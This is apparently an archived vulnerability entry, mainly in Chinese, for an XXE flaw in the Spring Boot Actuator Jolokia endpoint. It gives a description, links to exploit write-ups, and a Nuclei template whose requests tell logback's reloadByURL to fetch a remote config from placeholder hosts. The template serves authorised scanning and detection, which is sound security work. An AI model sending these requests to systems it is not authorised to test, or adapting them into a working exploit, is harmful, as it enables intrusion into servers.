---
title: 'springboot-actuators-jolokia-xxe: Spring Boot Actuators (Jolokia) XXE'
cve: ''
severity: 高危
type: ''
vendor: spring
product: Spring Boot Actuators Jolokia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/springboot/springboot-actuators-jolokia-xxe.yaml
biupoc_url: https://poc.biu.life/ti/CJMp4L_sVtjCZQsc3QfMqnZAAvV42dPkllfrAts4yWhFHtdc390wVCbJbp63p_NUPmYwBnNf0nfEcC-7HuDTM3QqlprE6IAKw_ABDAaZcw
references:
- https://github.com/mpgn/Spring-Boot-Actuator-Exploit
- https://beaglesecurity.com/blog/vulnerability/spring-boot-actuators-xxe.html
- https://www.acunetix.com/vulnerabilities/web/jolokia-xml-external-entity-xxe-vulnerability/
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/spring-actuators.html
- https://0xn3va.gitbook.io/cheat-sheets/framework/spring/spring-boot-actuators
- https://github.com/ping-0day/templates/blob/main/springboot-actuators-jolokia-xxe.yaml
- https://www.veracode.com/blog/research/exploiting-spring-boot-actuators
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Spring%20Boot/Spring%20Boot%20Actuator%20jolokia%20%E9%85%8D%E7%BD%AE%E4%B8%8D%E5%BD%93%E5%AF%BC%E8%87%B4%E7%9A%84XXE%E6%BC%8F%E6%B4%9E/
---

# springboot-actuators-jolokia-xxe: Spring Boot Actuators (Jolokia) XXE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CJMp4L_sVtjCZQsc3QfMqnZAAvV42dPkllfrAts4yWhFHtdc390wVCbJbp63p_NUPmYwBnNf0nfEcC-7HuDTM3QqlprE6IAKw_ABDAaZcw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Spring Boot Actuators Jolokia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in Spring Boot Actuators's 'jolokia' endpoint allows remote attackers to perform an XML External Entities (XXE) attack and include content stored on a remote server as if it was its own. This has the potential to allow the execution of arbitrary code and/or disclosure of sensitive information from the target machine.

## PoC

```yaml
id: springboot-actuators-jolokia-xxe

info:
  name: Spring Boot Actuators (Jolokia) XXE
  author: dwisiswant0,ipanda
  severity: high
  description: A vulnerability in Spring Boot Actuators's 'jolokia' endpoint allows remote attackers to perform an XML External Entities (XXE) attack and include content stored on a remote server as if it was its own. This has the potential to allow the execution of arbitrary code and/or disclosure of sensitive information from the target machine.
  reference:
    - https://www.veracode.com/blog/research/exploiting-spring-boot-actuators
    - https://github.com/mpgn/Spring-Boot-Actuator-Exploit
  classification:
    cwe-id: CWE-611
  metadata:
    max-request: 2
  tags: springboot,jolokia,xxe,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jolokia/exec/ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator/reloadByURL/http:!/!/nonexistent:31337!/logback.xml"
      - "{{BaseURL}}/actuator/jolokia/exec/ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator/reloadByURL/http:!/!/random:915!/logback.xml"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "http:\\/\\/nonexistent:31337\\/logback.xml"
          - "reloadByURL"
          - "JoranException"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008524eb32fe87f060e4c281e6573307a964603af3bfda8f532c97b0aad3fca0590220378bb8c91547e91fe5162428bd98bddea7b43e0bd3455402fa29f2c4bda405f5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_springboot-actuators-jolokia-xxe-spring-boot-actuators-jolokia-xxe.yaml`](../../pocs/2025/2025_springboot-actuators-jolokia-xxe-spring-boot-actuators-jolokia-xxe.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/springboot/springboot-actuators-jolokia-xxe.yaml
- https://github.com/mpgn/Spring-Boot-Actuator-Exploit
- https://beaglesecurity.com/blog/vulnerability/spring-boot-actuators-xxe.html
- https://www.acunetix.com/vulnerabilities/web/jolokia-xml-external-entity-xxe-vulnerability/
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/spring-actuators.html
- https://0xn3va.gitbook.io/cheat-sheets/framework/spring/spring-boot-actuators
- https://github.com/ping-0day/templates/blob/main/springboot-actuators-jolokia-xxe.yaml
- https://www.veracode.com/blog/research/exploiting-spring-boot-actuators
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Spring%20Boot/Spring%20Boot%20Actuator%20jolokia%20%E9%85%8D%E7%BD%AE%E4%B8%8D%E5%BD%93%E5%AF%BC%E8%87%B4%E7%9A%84XXE%E6%BC%8F%E6%B4%9E/
